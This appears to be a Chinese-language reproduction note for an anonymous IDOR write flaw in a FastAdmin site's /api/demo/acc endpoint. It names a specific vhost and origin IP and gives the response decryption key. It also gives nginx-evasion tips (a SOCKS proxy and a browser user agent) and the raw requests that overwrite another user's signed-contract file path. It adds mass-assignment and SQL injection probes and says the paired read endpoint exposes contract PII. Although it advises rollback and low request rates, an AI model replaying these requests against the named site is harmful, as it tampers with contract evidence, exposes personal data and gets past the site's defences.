# FastAdmin demo 控制器 /api/demo/acc 匿名 IDOR 写入（合同签署字段）

## 指纹与适用面

- 内核：FastAdmin（PHP），接口形式 `/api/<Controller>/<action>`，本条为 `Demo` 控制器。
- 入口：`https://<目标>/api/demo/send`（读）、`https://<目标>/api/demo/acc`（写）。
- 目标站点为多 vhost 部署，业务域名与源站 IP 可能不同（本条：业务 vhost `sslk.fdsfsggsdgfsd.com`，源站 `18.163.130.99`）。请求务必带正确 Host/SNI，否则会落到默认站。
- 业务面：合同/签约记录表，读分支返回 `id / user_id / contract / sign / status / frequency / updatetime`。

## 前置条件

1. 无需任何账号、Cookie、Token、Referer。
2. 能解析并访问目标 `/api` 路由。实测注意：**python-requests 直连会被 nginx 打 403/548**；改用 `curl.exe` + `socks5h://` 独立出口 + 浏览器 UA 后正常。
3. 响应是加密体，必须能本地解密才能判读。本次实测口径：
   - 响应体先按「9-补数」补齐 → base64 解码 → **AES-256-CBC，key = md5("1231231231231231")**。
   - IV / 补位细节以该站前端 crypto 工具函数的实际实现为准（本条按上述口径全部解出成功）。
4. 写分支的响应 `code:1` 不代表写入成功，**必须靠读分支回读判定**。

## 复现步骤（匿名）

### 0. 基线读（取 id 与 contract 原值，供对比和回滚）

```
POST /api/demo/send HTTP/1.1
Host: <目标 vhost>
Content-Type: application/x-www-form-urlencoded

body: 空
```

响应 200，解密后形如：

```json
{"code":1,"msg":"success","data":[
  {"id":2,"user_id":2,
   "contract":"/uploads/20251012/8db657ce30176e67f88a5a9f68b9557d.png",
   "sign":"/uploads/20250508/16849690cd20c9d0abd5ec47750a1a75.png",
   "status":1,"frequency":1,"updatetime":1746710056},
  ... 共 29 行
]}
```

### 1. 写 sentinel（匿名，无 Cookie/Token）

```
POST /api/demo/acc HTTP/1.1
Host: <目标 vhost>
Content-Type: application/x-www-form-urlencoded

id=2&contract=/uploads/artx40191_probe_a.png
```

响应：

```json
{"code":1,"msg":"success","data":null}
```

### 2. 读回判定（关键）

重复步骤 0，解密后看 `id=2` 这一行：

```json
{"id":2,"user_id":2,"contract":"/uploads/artx40191_probe_a.png", ...}
```

`contract` 已变、`user_id` 未变 ⇒ **匿名改写他人（user_id=2）合同行成立**。

### 3. 回滚并二次读回

```
POST /api/demo/acc HTTP/1.1

id=2&contract=/uploads/20251012/8db657ce30176e67f88a5a9f68b9557d.png
```

再读回两次，`contract` 均恢复原值 ⇒ 零残留。

## 判据与边界（已实测）

| 测试 | 请求 | 结果 | 结论 |
|---|---|---|---|
| 写未授权 | `id=2&contract=<sentinel>` 无凭据 | 200 `code:1 success` | 请求被接受 |
| 持久化 | 匿名读回 | row2.contract = sentinel，user_id 仍 2 | **IDOR 写成立** |
| mass-assignment | `id=2&contract=<原值>&user_id=999999&status=7&frequency=8&sign=/uploads/...probe_sign.png` | 读回 user_id=2 / status=1 / frequency=1 / sign 未变 / updatetime 未变 | 更新字段白名单，仅 contract 等少数列可写；mass-assignment 不成立 |
| SQL 注入 | `id=2 and 1=1` 与 `id=2 and 1=2` | 两者都写入/命中 id=2 | id 位被 intval，不构成注入 |
| 存在性校验 | `id=999999&contract=artx` | 200 `{"code":1,"msg":"id异常"}`（132B） | 先按 id 读行，读不到即返回，不进更新语句 |

## 影响

- 任意匿名者可把他人合同行的 `contract`（签署图/合同文件路径）改成任意值 → 替换签署图、篡改签约证据、造成合同展示与举证链断裂。
- 与同控制器读分支 `/api/demo/send` 的匿名读面叠加，形成完整数据面：先匿名读出全部合同行（含真实姓名/身份证/签约图路径等 PII），再按 id 精准改写；本条正是用该读面做写入判定与回滚的。
- 该读面为独立缺陷，已有单独结论，勿与本条混为一条。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 403 / 548 / 空响应 | nginx 层按源/IP/UA 拦截；换 curl.exe + 独立出口 + 浏览器 UA，勿用 requests 默认指纹 |
| 返回 404 或落到别的页面 | Host/SNI 不对，命中默认 vhost |
| 写返回 code:1 但读回没变 | 目标列不在白名单（本条只有 contract 等）；或 id 不存在（实际会回「id异常」） |
| 响应解不出明文 | 补位/IV/模式与前端实现不一致；按前端 crypto 函数校正 |
| `id异常` | 该 id 行不存在，存在性校验先于更新 |

## 操作注意

- 只对自建 sentinel 值写入，并保留原值立即回滚；写前写后各读一次，回滚后再读两次。
- 频率压到 ≤0.3rps（本次全程 17 发），不要在真实合同行上批量刷。
- 记录落盘原始响应体，便于事后证明与回滚核对。